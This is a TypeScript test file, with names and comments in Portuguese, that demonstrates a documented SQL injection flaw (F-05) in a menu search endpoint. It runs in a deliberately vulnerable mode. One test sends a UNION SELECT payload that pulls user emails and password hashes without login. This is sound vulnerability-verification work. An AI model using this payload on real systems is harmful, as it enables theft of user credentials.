// Prova da F-05 (injeção de SQL na busca do cardápio) — ver docs/falhas/F-05.md
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { GET as getPratos } from '../../app/api/pratos/route';
import { buscarPratos } from '../../lib/cardapio';
import { modoSeguro } from '../../lib/modo';
import { prepararBancoTemporario } from '../banco-temporario';
import { ligarModoVulneravel } from './apoio';

let limpar: () => void;
let restaurarModo: () => void;

beforeAll(async () => {
  restaurarModo = ligarModoVulneravel();
  limpar = await prepararBancoTemporario();
});

afterAll(() => {
  limpar();
  restaurarModo();
});

type PratoResposta = { id: number; nome: string; descricao: string };

async function buscar(busca: string): Promise<{ status: number; pratos: PratoResposta[] }> {
  const url = `http://127.0.0.1/api/pratos?busca=${encodeURIComponent(busca)}`;
  const resposta = getPratos(new Request(url));
  const corpo = (await resposta.json()) as { pratos?: PratoResposta[] };
  return { status: resposta.status, pratos: corpo.pratos ?? [] };
}

describe('F-05 — modo vulneravel: a falha existe', () => {
  it('roda no modo vulneravel', () => {
    expect(modoSeguro()).toBe(false);
  });

  it("busca=' UNION SELECT ... FROM usuarios -- devolve e-mails e hashes de senha (sem login)", async () => {
    const { status, pratos } = await buscar("' UNION SELECT id, 0, email, senha_hash, 1 FROM usuarios --");
    expect(status).toBe(200);
    const emails = pratos.map((p) => p.nome);
    expect(emails).toEqual(expect.arrayContaining(['ana@exemplo.test', 'bruno@exemplo.test', 'admin@exemplo.test']));
    const hashes = pratos.map((p) => p.descricao).filter((d) => d.startsWith('scrypt$'));
    expect(hashes).toHaveLength(3);
  });

  it("primeiro sinal: uma busca legítima com apóstrofo (d'água) quebra o SQL", () => {
    expect(() => buscarPratos("d'água")).toThrow(/SQLITE_ERROR|syntax error|unrecognized token/i);
  });
});
